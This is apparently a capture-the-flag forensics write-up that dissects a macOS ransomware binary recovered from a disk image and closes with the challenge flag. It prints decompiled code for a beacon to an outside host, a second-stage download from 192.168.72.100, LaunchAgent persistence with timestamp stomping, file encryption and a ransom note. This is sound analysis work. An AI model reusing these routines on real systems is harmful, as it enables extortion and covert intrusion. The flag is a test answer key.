## Rosetta II

### Where Rosetta I left off

Rosetta I pinned the entry point. A poisoned automount entry ran an attacker binary through the autofs path traversal, and that binary encrypted Jonathan's files and dropped a LaunchAgent to come back on every login. Now we pull it off the image and take it apart.

Same E01, same `shell.py` as the last stage.

### Pulling the binary

The first stage turned up three LaunchAgents in Jonathan's `Library/LaunchAgents`: `com.apple.diagnosticd.plist`, `com.apple.mdworker.plist`, and `com.apple.systemupdate.plist`, all look like `com.apple.*` names. Start with mdworker:

```
/Users/j.whitfield/Library/LaunchAgents$ cat com.apple.mdworker.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
  <key>Label</key><string>com.apple.mdworker</string>
  <key>ProgramArguments</key><array><string>/Users/j.whitfield/Library/Application Support/.com.apple.mdworker/mdworker</string></array>
  <key>RunAtLoad</key><true/>
  <key>KeepAlive</key><true/>
</dict></plist>

/Users/j.whitfield/Library/LaunchAgents$ 
```

The `ProgramArguments` point at `~/Library/Application Support/.com.apple.mdworker/mdworker`. Not a system tool. It's a copy of the malware sitting in a hidden directory, `.com.apple.mdworker`, named to pass for one of the real `com.apple.*` support folders.

The containing path has a space in it, `Application Support`, and `shell.py`'s `extract` splits its arguments on whitespace. So cd into the directory and pull the file out by its bare name:

```
/Users/j.whitfield/Library/Application Support/.com.apple.mdworker$ ls
  f     139864  mdworker
/Users/j.whitfield/Library/Application Support/.com.apple.mdworker$ 
```
```
/Users/j.whitfield/Library/Application Support/.com.apple.mdworker$ extract mdworker /tmp/mdworker
  -> /tmp/mdworker (139864 bytes)
/Users/j.whitfield/Library/Application Support/.com.apple.mdworker$ 
```

That writes the binary to `/tmp/mdworker` on my own disk. Checking what it is:

```
pineapple@pineapple ~ % file /tmp/mdworker
/tmp/mdworker: Mach-O 64-bit executable arm64
pineapple@pineapple ~ % 
```

A single ARM64 Mach-O. 

### beacon

Open it in IDA and follow `start`. This is the main ransomware component, and its strings are XOR-obfuscated with the repeating key `FE ED FA CF`. Decode the strings, follow the imported calls, and the behavior comes apart cleanly.

Decoded names include:
- `.com.apple.mdworker`
- `mdworker`
- `com.apple.mdworker`
- `libSystem.B.dylib`
- `companion_helper`

The execution flow:

#### Callback

```c
v53 = snprintf(__str, 0x100u,
               "%s uid=%u euid=%u gid=%u egid=%u pid=%d ppid=%d",
               "PINEAPPLE", v12, v11, v10, v9, v8, v7);
if (v53 > 0 && (unsigned __int64)v53 < 0x100) {
  sub_100001F44(&v51, "192.168.72.100");
  sub_100001F78(v52, &v51, 31337);
  if ((sub_100001FB4(v52) & 1) != 0) {
    sub_100002040(&v50, __str, v53);
    sub_100001FD4(v52, &v50);
  }
  sub_10000207C(v52);
}
```

- `sub_100001F78` constructs the TCP transport
- `sub_100001FB4` checks whether it connected
- `sub_100001FD4` sends the formatted message.

The process opens a TCP connection to `192.168.72.100:31337` right away. On success it sends the plaintext line

```text
PINEAPPLE uid=<uid> euid=<euid> gid=<gid> egid=<egid> pid=<pid> ppid=<ppid>
```

It's one-way. Nothing is read back.

#### Persistence

```c
sub_1000020A8(&v49, *v65);
sub_100002168(&v48, &v64, &v54);
v2 = sub_100002274(&v48);
(*(void (__fastcall **)(std::string *__return_ptr, __int64,
                        std::string *, std::string *, std::string *))
   (*(_QWORD *)v2 + 16LL))(&v47, v2, &v49, &v62, &v61);
v3 = sub_100002274(&v48);
(*(void (__fastcall **)(__int64, std::string *, std::string *))
   (*(_QWORD *)v3 + 24LL))(v3, &v47, &v60);
```

It resolves the logged-in user's home directory and its own executable path, then copies itself to:

```text
~/Library/Application Support/.com.apple.mdworker/mdworker
```

It creates the LaunchAgent `~/Library/LaunchAgents/com.apple.mdworker.plist`, configured with `RunAtLoad` and `KeepAlive`, and loads it with `launchctl load -w`.

The copied binary and plist are timestamp-stomped to look older, using `/usr/lib/libSystem.B.dylib` as the reference.

#### The Ransom Note

```c
std::operator+<char>(&v34, "/tmp/", &v58);
sub_10000253C(
    v36, &v34,
    "Your files have been encrypted.\n"
    "Send 2.5 BTC to bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh\n"
    "Contact h4ld3nbr00k@proton.me with proof of payment to receive the decryption key.\n"
    "You have 72 hours.");
```

`sub_10000253C` receives the cipher object, output path, and ransom text, and writes the encrypted-message shell script.

```c
__int64 __fastcall sub_10000253C(_QWORD *a1, __int64 a2, const char *a3)
{
  size_t v3; // x0
  __int64 v4; // x0
  const char *v5; // x0
  const char *v6; // x0
  const char *v7; // x0
  const char *v9; // [xsp+18h] [xbp-108h]
  const char *v10; // [xsp+20h] [xbp-100h]
  __int64 v11; // [xsp+40h] [xbp-E0h]
  __int64 v12; // [xsp+48h] [xbp-D8h]
  __int64 v13; // [xsp+50h] [xbp-D0h]
  __int64 v16; // [xsp+68h] [xbp-B8h]
  FILE *v17; // [xsp+78h] [xbp-A8h]
  std::string v18; // [xsp+80h] [xbp-A0h] BYREF
  std::string v19; // [xsp+98h] [xbp-88h] BYREF
  std::string v20; // [xsp+C0h] [xbp-60h] BYREF
  int v21; // [xsp+DCh] [xbp-44h]
  _BYTE v22[24]; // [xsp+E0h] [xbp-40h] BYREF
  const char *v23; // [xsp+F8h] [xbp-28h]
  __int64 v24; // [xsp+100h] [xbp-20h]
  _QWORD *v25; // [xsp+108h] [xbp-18h]

  v25 = a1;
  v24 = a2;
  v23 = a3;
  v16 = *a1;
  v3 = strlen(a3);
  (*(void (__fastcall **)(__int64, const char *, size_t))(*(_QWORD *)v16 + 16LL))(v16, a3, v3);
  if ( (sub_100007A8C(v22) & 1) != 0 )
  {
    v21 = 1;
  }
  else
  {
    v13 = (*(__int64 (__fastcall **)(_QWORD))(*(_QWORD *)*a1 + 24LL))(*a1);
    sub_100007AB0(&v20, v13, 32);
    v12 = (*(__int64 (__fastcall **)(_QWORD))(*(_QWORD *)*a1 + 32LL))(*a1);
    sub_100007AB0(&v19, v12, 16);
    v11 = sub_100006FB0();
    v4 = sub_100004098(v22);
    sub_100007AB0(&v18, v11, v4);
    v5 = (const char *)sub_100003464(v24);
    v17 = fopen(v5, "w");
    if ( v17 )
    {
      v9 = (const char *)sub_100003464(&v20);
      v10 = (const char *)sub_100003464(&v19);
      v6 = (const char *)sub_100003464(&v18);
      fprintf(
        v17,
        "#!/bin/bash\n"
        "KEY=\"%s\"\n"
        "IV=\"%s\"\n"
        "CT=\"%s\"\n"
        "MSG=$(printf '%%s' \"$CT\" | xxd -r -p | openssl enc -d -aes-256-cbc -K \"$KEY\" -iv \"$IV\" 2>/dev/null)\n"
        "[ -z \"$MSG\" ] && MSG=\"decryption failed\"\n"
        "osascript -e 'tell application \"Terminal\"' -e 'activate' -e 'do script \"clear; printf \\\"%%s\\\" \\\"'\"$MSG"
        "\"'\\\"\"' -e 'end tell' 2>/dev/null\n",
        v9,
        v10,
        v6);
      fclose(v17);
      v7 = (const char *)sub_100003464(v24);
      chmod(v7, 0x1EDu);
      sub_100007B8C(v24, a1 + 1);
      v21 = 0;
    }
    else
    {
      v21 = 1;
    }
    std::string::~string(&v18);
    std::string::~string(&v19);
    std::string::~string(&v20);
  }
  return sub_1000038A0(v22);
}
```

The output is `/tmp/companion_helper`, a shell script holding the ransom message as AES-256-CBC ciphertext. The script carries the key, IV, and ciphertext inline, decrypts with `openssl`, and shows the result in Terminal through `osascript`.

The message asks for 2.5 BTC, gives a Bitcoin address and a Proton Mail contact, and claims a 72-hour deadline.

#### Stage 2 Download

```c
sub_100001F44(&v31, "192.168.72.100");
sub_1000027B8(v32, &v31, 8080);
std::string::~string(&v31);
std::string::basic_string(&v29, &v64);
sub_1000027F4(v30, v32, &v29);
std::string::~string(&v29);
sub_100002830(v30);
sub_100002368(&v28, &v64, "/Desktop/SystemUpdate.app");
sub_10000229C(&v28, 1792497600);
std::string::~string(&v28);
sub_100002368(&v27, &v64, "/Desktop/SystemUpdate.app/Contents");
sub_10000229C(&v27, 1792497600);
std::string::~string(&v27);
sub_100002368(&v26, &v64, "/Desktop/SystemUpdate.app/Contents/MacOS/SystemUpdate");
sub_10000229C(&v26, 1792497660);
std::string::~string(&v26);
std::string::basic_string(&v24, &v64);
```

It connects to `192.168.72.100:8080` and makes HTTP/1.0 GET requests for:

```text
/SystemUpdate.app/Contents/MacOS/SystemUpdate
/SystemUpdate.app/Contents/Info.plist
```

The responses are saved under `~/Desktop/SystemUpdate.app/...`, made executable, and ad-hoc signed with `codesign --force --deep -s -`. The app files are timestamp-stomped as well.

That second-stage app belongs to Rosetta III. Leave it on the Desktop.

#### A decoy LaunchAgent

```c
sub_100002B4C(v25, &v24);
sub_100002B80(v25, &v57, &v56, &v55);
v23 = 1790856000;
sub_10000229C(&v56, 1790856000);
sub_100002368(&v20, &v64, "/Library/LaunchAgents/");
sub_100002328(&v21, &v20, &v57);
sub_100002484(&v22, &v21, ".plist");
sub_10000229C(&v22, 1790856000);
```

```c
void __fastcall sub_100002B80(__int64 a1, __int64 a2, __int64 a3, __int64 a4)
{
  const char *v4; // x0
  const char *v5; // x0
  const char *v6; // x0
  const char *v7; // x0
  const char *v8; // x0
  const char *v9; // x0
  const char *v10; // x0
  const char *v11; // [xsp+18h] [xbp-118h]
  FILE *v12; // [xsp+20h] [xbp-110h]
  std::string v14; // [xsp+50h] [xbp-E0h] BYREF
  std::string v15; // [xsp+68h] [xbp-C8h] BYREF
  int v16; // [xsp+84h] [xbp-ACh]
  std::string v17; // [xsp+88h] [xbp-A8h] BYREF
  std::string v18; // [xsp+A0h] [xbp-90h] BYREF
  std::string v19; // [xsp+B8h] [xbp-78h] BYREF
  std::string v20; // [xsp+E0h] [xbp-50h] BYREF
  FILE *v21; // [xsp+F8h] [xbp-38h]
  __int64 v22; // [xsp+100h] [xbp-30h]
  __int64 v23; // [xsp+108h] [xbp-28h]
  __int64 v24; // [xsp+110h] [xbp-20h]
  __int64 v25; // [xsp+118h] [xbp-18h]

  v25 = a1;
  v24 = a2;
  v23 = a3;
  v22 = a4;
  v4 = (const char *)sub_100003464(a3);
  v21 = fopen(v4, "w");
  if ( v21 )
  {
    v5 = (const char *)sub_100003464(v22);
    fprintf(
      v21,
      "#!/bin/bash\n"
      "LOG=\"%s\"\n"
      "while true; do\n"
      "  echo \"--- $(date +%%s) ---\" >> \"$LOG\"\n"
      "  system_profiler SPHardwareDataType SPNetworkDataType >> \"$LOG\" 2>/dev/null\n"
      "  sleep 3600\n"
      "done\n",
      v5);
    fclose(v21);
    v6 = (const char *)sub_100003464(v23);
    chmod(v6, 0x1EDu);
    sub_100002368(a1, (__int64)"/Library/LaunchAgents", (__int64)&v20);
    v7 = (const char *)sub_100003464((__int64)&v20);
    mkdir(v7, 0x1EDu);
    sub_100002368((__int64)&v20, (__int64)"/", (__int64)&v17);
    sub_100002328((__int64)&v17, v24, (__int64)&v18);
    sub_100002484(&v18, ".plist", (__int64)&v19);
    std::string::~string(&v18);
    std::string::~string(&v17);
    v8 = (const char *)sub_100003464((__int64)&v19);
    v21 = fopen(v8, "w");
    if ( v21 )
    {
      v12 = v21;
      v11 = (const char *)sub_100003464(v24);
      v9 = (const char *)sub_100003464(v23);
      fprintf(
        v12,
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
        "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
        "<plist version=\"1.0\"><dict>\n"
        "  <key>Label</key><string>%s</string>\n"
        "  <key>ProgramArguments</key><array><string>/bin/bash</string><string>%s</string></array>\n"
        "  <key>RunAtLoad</key><true/>\n"
        "  <key>KeepAlive</key><true/>\n"
        "</dict></plist>\n",
        v11,
        v9);
      fclose(v21);
      std::operator+<char>(&v14, "launchctl load -w \"", &v19);
      sub_100002484(&v14, "\" >/dev/null 2>&1", (__int64)&v15);
      std::string::~string(&v14);
      v10 = (const char *)sub_100003464((__int64)&v15);
      system(v10);
      std::string::~string(&v15);
      v16 = 0;
    }
    else
    {
      v16 = 1;
    }
    std::string::~string(&v19);
    std::string::~string(&v20);
  }
}
```

A fake diagnostic service is installed as `com.apple.diagnosticd`. Its script is `/var/tmp/.diagnosticd`, which runs `system_profiler SPHardwareDataType SPNetworkDataType` once an hour and appends the output to `/var/tmp/.diag`. Same `RunAtLoad` and `KeepAlive` settings, so it reads as a normal macOS diagnostic agent.

There's no payload behind it. It loops `system_profiler` and writes a log, nothing more. This is the third plist from Jonathan's `LaunchAgents` folder, and it's bait. An analyst who stops at "found a suspicious persistent agent" lands on the harmless one and misses the beacon.

#### File Encryption

```c
sub_100002E3C(v69);
if ( (sub_100002E68(v69) & 1) != 0 )
{
  v6 = sub_100002E84(v69);
  sub_1000024C4(v68, v6, &unk_100019546);
  std::string::basic_string(&v17, &v64);
  std::string::basic_string(&v16, &v62);
  sub_100001F44(&v15, "helper_cache");
  sub_100002EA8(v18, &v17, &v16, &v15, v68, 1792065600);
  std::string::~string(&v15);
  std::string::~string(&v16);
  std::string::~string(&v17);
  std::string::basic_string(&v13, &v64);
  sub_100002EFC(v14, &v13, v18);
  std::string::~string(&v13);
  sub_100002F38(v14);
  v4 = sub_100003094(v69);
  sub_1000030E8(v4);
  v67 = 0;
  v19 = 1;
  sub_100003104(v14);
  sub_100003130(v18);
  sub_10000315C(v68);
}
else
{
  v67 = 1;
  v19 = 1;
}
```

> create session-key state
```c
__int64 __fastcall sub_100002E3C(__int64 a1)
{
  sub_10000880C();
  return a1;
}
__int64 __fastcall sub_10000880C(__int64 a1)
{
  void *v1; // x0
  const char *v2; // x0
  const void *v3; // x0
  int v5; // [xsp+24h] [xbp-10ACh]
  FILE *__stream; // [xsp+70h] [xbp-1060h]
  std::string v8; // [xsp+78h] [xbp-1058h] BYREF
  std::string v9; // [xsp+90h] [xbp-1040h] BYREF
  _BYTE v10[2]; // [xsp+AAh] [xbp-1026h] BYREF
  int v11; // [xsp+BCh] [xbp-1014h]
  __int64 v12; // [xsp+C0h] [xbp-1010h]
  __int64 v13; // [xsp+C8h] [xbp-1008h]
  char v14[4064]; // [xsp+D0h] [xbp-1000h] BYREF
  std::string::value_type __str[8]; // [xsp+10B0h] [xbp-20h] BYREF

  v12 = a1;
  v13 = a1;
  *(_OWORD *)a1 = 0u;
  *(_OWORD *)(a1 + 16) = 0u;
  sub_100008AF4(a1 + 32);
  *(_BYTE *)(a1 + 56) = 0;
  v11 = open("/dev/urandom", 0);
  if ( (v11 & 0x80000000) == 0 )
  {
    v1 = (void *)sub_100006F2C(a1);
    if ( read(v11, v1, 0x20u) == 32 )
    {
      if ( read(v11, v10, 2u) == 2 )
      {
        close(v11);
        snprintf(__str, 8u, "%02x%02x", v10[0], v10[1]);
        sub_100001F44((__int64)&v8);
        sub_100002484(&v8, __str, (__int64)&v9);
        sub_1000083E8(a1 + 32);
        std::string::~string(&v9);
        std::string::~string(&v8);
        v2 = (const char *)sub_100003464(a1 + 32);
        __stream = fopen(v2, "wb");
        if ( __stream )
        {
          v3 = (const void *)sub_100006F2C(a1);
          fwrite(v3, 1u, 0x20u, __stream);
          bzero(v14, 0xFE0u);
          fwrite(v14, 1u, 0xFE0u, __stream);
          fflush(__stream);
          v5 = fileno(__stream);
          fsync(v5);
          fclose(__stream);
          sync();
          *(_BYTE *)(a1 + 56) = 1;
        }
      }
      else
      {
        close(v11);
      }
    }
    else
    {
      close(v11);
    }
  }
  return v13;
}
```

> walk home directory
```c
FTS *__fastcall sub_100002F38(__int64 a1)
{
  FTS *result; // x0
  __int64 v2; // [xsp+8h] [xbp-78h]
  std::string v4; // [xsp+38h] [xbp-48h] BYREF
  FTSENT *v5; // [xsp+50h] [xbp-30h]
  FTS *v6; // [xsp+58h] [xbp-28h]
  __int64 v7; // [xsp+60h] [xbp-20h]
  char *v8[2]; // [xsp+68h] [xbp-18h] BYREF

  v7 = a1;
  v8[0] = (char *)sub_100003464(a1 + 8);
  v8[1] = nullptr;
  result = fts_open(v8, 20, nullptr);
  v6 = result;
  if ( result )
  {
    while ( 1 )
    {
      v5 = fts_read(v6);
      if ( !v5 )
        break;
      if ( v5->fts_info == 8 )
      {
        v2 = *(_QWORD *)(a1 + 32);
        sub_100001F44((__int64)&v4);
        (*(void (__fastcall **)(__int64, std::string *))(*(_QWORD *)v2 + 16LL))(v2, &v4);
        std::string::~string(&v4);
      }
    }
    return (FTS *)fts_close(v6);
  }
  return result;
}
```

> unlink session-key file
```
__int64 __fastcall sub_100003094(__int64 a1)
{
  const char *v1; // x0

  if ( (sub_100016D7C(a1 + 32) & 1) == 0 )
  {
    v1 = (const char *)sub_100003464(a1 + 32);
    unlink(v1);
  }
  return sub_100016DA8(a1 + 32);
}
```

The malware walks the user's home directory with `fts` and touches only regular, non-empty files no larger than 2 MiB.

Each file is encrypted with AES-256-CBC and PKCS#7 padding. A fresh random 32-byte session key is generated and parked in a 4-KiB file named `/tmp/.session_<random-suffix>`. The encrypted output lands in the home directory as:

```
~/helper_cache_<4-hex-digit-index>.bin
```

The original file is then unlinked. The session file is unlinked after the walk, and the key is not securely overwritten first. The output uses a fixed IV baked into the binary, so the session key is the only per-run secret this component has.

These paths are skipped, so the malware keeps working:
- the persistence directory;
- paths containing `LaunchAgents/com.apple.mdworker`;
- files whose basename begins with `helper_cache`;
- `/Library/Preferences/`;
- `SystemUpdate.app`;
- paths containing `com.apple.diagnosticd`;
- `/var/tmp/.diag`.

#### Cleanup

```c
__int64 sub_1000030E8()
{
  return system("mount | grep '192.168.72.100' | awk '{print $3}' | while read mp; do umount -f \"$mp\" 2>/dev/null; done");
}
```

Last, it runs a shell pipeline that finds mounted NFS shares tied to `192.168.72.100` and force-unmounts them:

```
mount | grep '192.168.72.100' | awk '{print $3}' | while read mp; do umount -f "$mp" 2>/dev/null; done
```

### The session key file is gone

The encryption routine hands us the shape of the AES key file but not the file. The key is read from `/dev/urandom`, written to `/tmp/.session_` plus a 4-hex suffix built from two more random bytes (`snprintf(__str, 8u, "%02x%02x", ...)`), and `unlink`ed once the walk finishes. The suffix is different every run, and on a live box the file is already gone by the time anyone looks.

A deleted file is not a vanished one. APFS keeps directory entries as records in a B-tree, and `unlink` frees the record without scrubbing the bytes behind it. The name stays in that freed space until something reuses the block. `shell.py` only walks the live filesystem, so it won't list the file, but we can read the raw APFS container off the image and scan it for the literal `.session_` marker. Same evidence open as `shell.py`, reading bytes instead of walking inodes:

```
from dissect.volume import disk
from dissect.evidence.ewf import EWF
s = disk.Disk(EWF(open("/Users/pineapple/Desktop/evidence.E01","rb")).open()).partitions[1].open()
o = 0
step = 1 << 24
while True:
    s.seek(o)
    b = s.read(step + 16)
    if not b: break
    i = 0
    while True:
        i = b.find(b".session_", i)
        if i < 0: break
        print(hex(o + i), b[i:i+13])
        i += 1
    o += step
```

```
pineapple@pineapple ~ % python x.py
0x3bef8b86 b'.session_dfa2'
0x3dc0aefc b'.session_796e'
```

Two names come back out of the freed records: `.session_dfa2` and `.session_796e`. Both are real leftovers from the attack. Nothing on the image says which run was the live one that encrypted Jonathan's files, so either is accepted. Put the `/tmp/` prefix the binary hardcodes back on the front and the path is `/tmp/.session_dfa2`.

The key bytes themselves are gone. The data block that held them was released on delete and imaged as zeros. Only the path is wanted here, and we have it.

### The flag

Four pieces, all pulled from the binary and the image.

Attacker's email address: `h4ld3nbr00k@proton.me`, embedded in the ransom message `beacon` writes to `/tmp/companion_helper`.

Path to the temporary AES key file: `/tmp/.session_dfa2`. The binary gives the `/tmp/.session_` pattern; carving the freed B-tree records recovers the suffix. `/tmp/.session_796e` is accepted too.

Persistence directory: `.com.apple.mdworker`, the hidden folder under `~/Library/Application Support/` the beacon copies itself into.

Obfuscation key: `FEEDFACF`, the 4-byte repeating XOR key over the binary's strings.

```
nite{h4ld3nbr00k@proton.me_/tmp/.session_dfa2_.com.apple.mdworker_FEEDFACF}
```
